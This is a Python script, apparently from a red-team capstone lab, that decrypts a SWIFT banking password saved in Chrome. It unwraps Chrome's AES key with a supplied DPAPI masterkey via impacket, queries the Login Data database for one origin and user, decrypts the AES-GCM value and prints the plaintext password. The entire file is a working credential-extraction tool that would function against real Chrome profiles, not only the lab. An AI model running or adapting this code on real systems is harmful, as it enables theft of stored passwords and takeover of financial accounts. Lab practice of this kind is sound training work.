#!/usr/bin/env python3
"""Decrypt one SWIFT password saved by Chrome in the Capstone lab."""

import argparse
import base64
import json
import sqlite3
from pathlib import Path

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from impacket.dpapi import DPAPI_BLOB


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--local-state", type=Path, required=True)
    parser.add_argument("--login-data", type=Path, required=True)
    parser.add_argument("--masterkey-hex", required=True)
    parser.add_argument(
        "--origin", default="http://swift.bank.thereserve.loc/login"
    )
    parser.add_argument("--user", default="a.holt@bank.thereserve.loc")
    args = parser.parse_args()

    key_hex = args.masterkey_hex.removeprefix("0x")
    masterkey = bytes.fromhex(key_hex)
    state = json.loads(args.local_state.read_text(encoding="utf-8"))
    encrypted_key = base64.b64decode(state["os_crypt"]["encrypted_key"])
    if not encrypted_key.startswith(b"DPAPI"):
        raise SystemExit("Local State não contém uma chave DPAPI do Chrome")

    chrome_key = DPAPI_BLOB(encrypted_key[5:]).decrypt(masterkey)
    if chrome_key is None or len(chrome_key) != 32:
        raise SystemExit("Falha ao abrir a chave AES do Chrome com a masterkey")

    with sqlite3.connect(str(args.login_data)) as db:
        rows = db.execute(
            "SELECT origin_url, username_value, password_value FROM logins "
            "WHERE origin_url = ? AND username_value = ?",
            (args.origin, args.user),
        ).fetchall()

    if len(rows) != 1:
        raise SystemExit(f"Esperada uma entrada SWIFT no Chrome; encontradas {len(rows)}")

    origin, user, value = rows[0]
    if value[:3] not in (b"v10", b"v11") or len(value) < 31:
        raise SystemExit("Formato de password_value do Chrome não reconhecido")
    nonce = value[3:15]
    ciphertext_and_tag = value[15:]
    password = AESGCM(chrome_key).decrypt(nonce, ciphertext_and_tag, None)
    print(f"{origin}\n{user}\n{password.decode('utf-8')}")


if __name__ == "__main__":
    main()
